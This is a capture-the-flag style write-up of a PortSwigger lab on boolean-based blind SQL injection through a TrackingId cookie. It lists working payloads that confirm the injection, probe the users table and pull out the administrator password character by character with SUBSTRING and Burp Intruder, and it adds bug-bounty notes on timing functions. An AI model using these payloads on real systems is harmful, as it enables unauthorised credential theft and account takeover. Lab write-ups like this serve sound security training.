## Lab Goal

Exploit a **Blind SQL Injection vulnerability** in the `TrackingId` cookie to retrieve the administrator password and log in as the `administrator` user.

---

# Vulnerability

The application uses a tracking cookie for analytics:

```http
TrackingId=Zhm4EQIJXeO53QSZ
```

The cookie value is inserted into a SQL query without proper sanitization.

The application does not display database results directly.

Instead, it reveals information through a conditional response:

```
Welcome back
```

---

# Discovery

Adding a single quote:

```sql
'
```

Payload:

```http
TrackingId=Zhm4EQIJXeO53QSZ'
```

Response:

```
Welcome back disappears
```

This indicates that the SQL query syntax was broken.

The cookie parameter is vulnerable to SQL Injection.

---

# Confirming Boolean-Based Blind SQL Injection

Because the application does not return query results, we test conditions and observe the response.

## TRUE Condition

Payload:

```sql
' AND 1=1--
```

Response:

```
Welcome back appears
```

---

## FALSE Condition

Payload:

```sql
' AND 1=2--
```

Response:

```
Welcome back disappears
```

---

# Conclusion

The vulnerability type is:

```
Boolean-Based Blind SQL Injection
```

The application leaks information by changing its response depending on whether the SQL condition is true or false.

---

# Testing Query Structure

## ORDER BY Test

Payload:

```sql
' ORDER BY 1--
```

Result:

```
Welcome back appears
```

Payload:

```sql
' ORDER BY 2--
```

Result:

```
Welcome back disappears
```

This indicates the original query contains only one column.

---

# UNION Test

Payload:

```sql
' UNION SELECT NULL--
```

Response:

```
Welcome back appears
```

This confirms that the injected query can execute.

However, UNION is not useful here because the application does not display database output.

---

# Confirming Administrator User Exists

Using the provided hints:

```
users table

username

password
```

Test:

```sql
' AND (SELECT 'a'
FROM users
WHERE username='administrator')='a'--
```

Response:

```
Welcome back appears
```

This confirms that:

```
administrator
```

exists in the users table.

---

# Finding Password Length

To determine the password length:

Payload:

```sql
' AND (SELECT LENGTH(password)
FROM users
WHERE username='administrator')=20--
```

Response:

```
Welcome back appears
```

Therefore:

```
Password length = 20 characters
```

---

# Extracting Password Characters

Blind SQL Injection allows extracting data one character at a time.

Used function:

```sql
SUBSTRING()
```

Syntax:

```sql
SUBSTRING(value, position, length)
```

---

## Testing First Character

Payload:

```sql
' AND SUBSTRING(
(SELECT password FROM users WHERE username='administrator'),
1,
1
)='a'--
```

The payload was tested using Burp Intruder.

The correct first character was:

```
i
```

---

# Automating Password Extraction with Intruder

Payload:

```sql
' AND SUBSTRING(
(SELECT password FROM users WHERE username='administrator'),
§1§,
1
)='§a§'--
```

Attack type:

```
Cluster Bomb
```

---

## Payload Position 1

Character position:

```
1-20
```

Example:

```
1
2
3
...
20
```

---

## Payload Position 2

Character list:

```
a-z

0-9
```

Intruder tested:

```
Position + Character
```

Example:

```
password character 1 = a
password character 1 = b

...

password character 2 = a
password character 2 = b
```

---

# Finding Correct Characters

In:

```
Grep - Match
```

Added:

```
Welcome back
```

If the response contained:

```
Welcome back
```

the tested character was correct.

---

# Final Result

Using Blind SQL Injection and Burp Intruder, the administrator password was extracted.

The credentials were used to:

```
Login as administrator
```

and complete the lab.

---

# Blind SQL Injection Workflow

```
Find Injection Point

        ↓

Confirm Boolean Behavior

        ↓

Identify Data Source

        ↓

Confirm User Exists

        ↓

Find Data Length

        ↓

Extract Data Character by Character

        ↓

Authenticate
```

---

# Key Learning Points

- Blind SQL Injection does not require visible database output.
- Information can be extracted using TRUE/FALSE conditions.
- Response differences can act as an information channel.
- `SUBSTRING()` allows character-by-character extraction.
- Burp Intruder can automate large numbers of boolean tests.

---

# Bug Bounty Notes

When testing Blind SQL Injection:

Look for:

```
Cookies

Tracking IDs

Search filters

Headers

API parameters
```

Useful functions:

## MySQL

```sql
SUBSTRING()

LENGTH()

SLEEP()
```

## PostgreSQL

```sql
SUBSTRING()

LENGTH()

pg_sleep()
```

## SQL Server

```sql
SUBSTRING()

LEN()

WAITFOR DELAY
```

---

# Payloads Used

Confirm SQL Injection:

```sql
'
```

Boolean TRUE:

```sql
' AND 1=1--
```

Boolean FALSE:

```sql
' AND 1=2--
```

Check user:

```sql
' AND (SELECT 'a'
FROM users
WHERE username='administrator')='a'--
```

Find password length:

```sql
' AND (SELECT LENGTH(password)
FROM users
WHERE username='administrator')=20--
```

Extract characters:

```sql
' AND SUBSTRING(
(SELECT password FROM users WHERE username='administrator'),
1,
1
)='i'--
```

Automated extraction:

```sql
' AND SUBSTRING(
(SELECT password FROM users WHERE username='administrator'),
§1§,
1
)='§a§'--
```

---

# PortSwigger Lab

**Category:** Blind SQL Injection

**Technique:** Boolean-Based Blind SQL Injection

**Injection Point:** TrackingId Cookie

**Lab:** Blind SQL injection with conditional responses